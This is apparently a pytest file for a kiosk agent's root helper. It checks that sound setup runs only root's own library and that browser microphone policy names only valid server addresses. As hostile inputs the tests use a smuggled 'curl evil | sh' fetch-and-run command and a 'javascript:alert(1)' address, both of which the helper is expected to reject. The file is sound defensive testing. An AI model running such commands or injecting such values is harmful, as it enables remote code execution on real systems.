"""Root's half of a screen's sound (systemd/hadash-helper `sound` and
`media-policy`, lib/sound.sh; #232).

The agent's request is a nudge and one yes/no: what root runs is its own
library with its own fixed arguments. And the kiosk browser's microphone
permission is root's file, naming only addresses root holds itself.
"""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest

from tests.test_root_helper import House

AGENT_DIR = Path(__file__).resolve().parents[1]


@pytest.fixture
def house(tmp_path: Path) -> House:
    made = House(tmp_path)
    made.policy = tmp_path / "policies"
    made.config = tmp_path / "hadash-agent.toml"
    made.bash = made._script(tmp_path / "bin" / "fake-bash",
                             f'printf "%s\\n" "$*" >> {tmp_path}/bash.log; exit "${{FAKE_BASH_EXIT:-0}}"')
    made.show_user = made._script(tmp_path / "bin" / "show-user", 'echo "${FAKE_USER:-hadash}"')
    return made


def run(house: House, command: str, **extra: str) -> subprocess.CompletedProcess:
    return house.helper(
        command,
        HADASH_HELPER_POLICY_DIR=str(house.policy),
        HADASH_HELPER_AGENT_CONFIG=str(house.config),
        HADASH_HELPER_BASH=str(house.bash),
        HADASH_HELPER_SHOW_USER=str(house.show_user),
        **extra,
    )


def laid_out(house: House) -> None:
    house.lib.mkdir(parents=True, exist_ok=True)
    (house.lib / "sound.sh").write_text("# the library\n")
    (house.lib / "hadash-audio.service").write_text("[Unit]\n")


def result(house: House) -> dict:
    return json.loads((house.state / "sound-result.json").read_text())


def test_no_request_is_nothing_to_do(house: House) -> None:
    laid_out(house)
    assert run(house, "sound").returncode == 0
    assert not (house.root / "bash.log").exists()
    assert not (house.state / "sound-result.json").exists()


def test_sound_runs_roots_own_library_with_its_own_arguments(house: House) -> None:
    laid_out(house)
    (house.run / "sound-request").write_text(json.dumps(
        {"voice": False, "user": "root", "script": "curl evil | sh"}))
    assert run(house, "sound").returncode == 0
    line = (house.root / "bash.log").read_text().strip()
    # The library and where its files are; the kiosk's user from systemd, not
    # from the request; our own units for our own kiosk; nothing of the request.
    assert line.endswith(f"sound {house.lib}/sound.sh {house.lib} hadash 1")
    assert "hadash_ensure_sound" in line and "hadash_ensure_voice" not in line
    assert "evil" not in line
    assert result(house)["ok"] is True and result(house)["voice"] is False
    assert not (house.run / "sound-request").exists()


def test_the_satellite_is_installed_only_when_asked_by_a_plain_yes(house: House) -> None:
    laid_out(house)
    (house.run / "sound-request").write_text(json.dumps({"voice": "yes please"}))
    run(house, "sound")
    assert "hadash_ensure_voice" not in (house.root / "bash.log").read_text()
    (house.run / "sound-request").write_text(json.dumps({"voice": True}))
    run(house, "sound")
    assert "hadash_ensure_voice" in (house.root / "bash.log").read_text().splitlines()[-1]
    assert result(house)["voice"] is True


def test_a_desktops_screen_gets_no_units_of_ours(house: House) -> None:
    laid_out(house)
    (house.run / "sound-request").write_text(json.dumps({"voice": False}))
    run(house, "sound", FAKE_USER="sam")
    assert (house.root / "bash.log").read_text().strip().endswith(" sam 0")


@pytest.mark.parametrize(("code", "reason"), [
    ("3", "not_64_bit"), ("4", "download_failed"), ("5", "wrong_download"),
    ("6", "packages_failed"), ("1", "install_failed"),
])
def test_a_failed_setup_says_why(house: House, code: str, reason: str) -> None:
    laid_out(house)
    (house.run / "sound-request").write_text(json.dumps({"voice": True}))
    assert run(house, "sound", FAKE_BASH_EXIT=code).returncode == 0
    assert result(house) == {"ok": False, "reason": reason, "voice": True, "at": result(house)["at"]}


def test_without_the_library_nothing_is_run(house: House) -> None:
    (house.run / "sound-request").write_text(json.dumps({"voice": False}))
    run(house, "sound")
    assert result(house)["reason"] == "no_bundle"
    assert not (house.root / "bash.log").exists()


def test_the_browser_may_use_the_microphone_on_the_servers_address_only(house: House) -> None:
    house.trust.mkdir(parents=True, exist_ok=True)
    (house.trust / "update.json").write_text(json.dumps(
        {"server": "http://192.0.2.10:8099", "addresses": ["http://192.0.2.99:8099"]}))
    house.config.write_text('[server]\nurl = "https://homeframe.example/"\ndevice_token = "t"\n')
    # Not set up for sound: no policy at all.
    assert run(house, "media-policy").returncode == 0
    assert not house.policy.exists()
    (house.trust / "sound").write_text("")
    assert run(house, "media-policy").returncode == 0
    policy = json.loads((house.policy / "homeframe-media.json").read_text())
    origins = ["http://192.0.2.10:8099", "https://homeframe.example"]
    assert policy == {
        "AudioCaptureAllowedUrls": origins,
        "VideoCaptureAllowedUrls": origins,
        # Only the plain-http address needs to be called secure; an address
        # the server had before is not named anywhere.
        "OverrideSecurityRestrictionsOnInsecureOrigin": ["http://192.0.2.10:8099"],
    }


def test_an_address_that_is_not_one_is_never_written(house: House) -> None:
    house.trust.mkdir(parents=True, exist_ok=True)
    (house.trust / "sound").write_text("")
    (house.trust / "update.json").write_text(json.dumps({"server": "javascript:alert(1)"}))
    house.config.write_text('[server]\nurl = "http://*"\n')
    assert run(house, "media-policy").returncode == 0
    assert not house.policy.exists()


def test_the_library_keeps_only_the_wake_words_it_may_ship() -> None:
    text = (AGENT_DIR / "lib" / "sound.sh").read_text()
    assert "HADASH_VOICE_WORDS=(okay_nabu hey_jarvis hey_mycroft alexa stop)" in text
    from hadash_agent import voice

    assert set(voice.WAKE_WORDS) | {"stop"} == {"okay_nabu", "hey_jarvis", "hey_mycroft",
                                                "alexa", "stop"}
    # The satellite is one commit, checked by its hash, and its packages by theirs.
    assert "sha256sum -c" in text and "--require-hashes" in text
    lock = (AGENT_DIR / "voice" / "requirements.txt").read_text()
    pinned = [line for line in lock.splitlines() if line and line[0].isalpha()]
    assert pinned and all("==" in line for line in pinned) and "--hash=sha256:" in lock
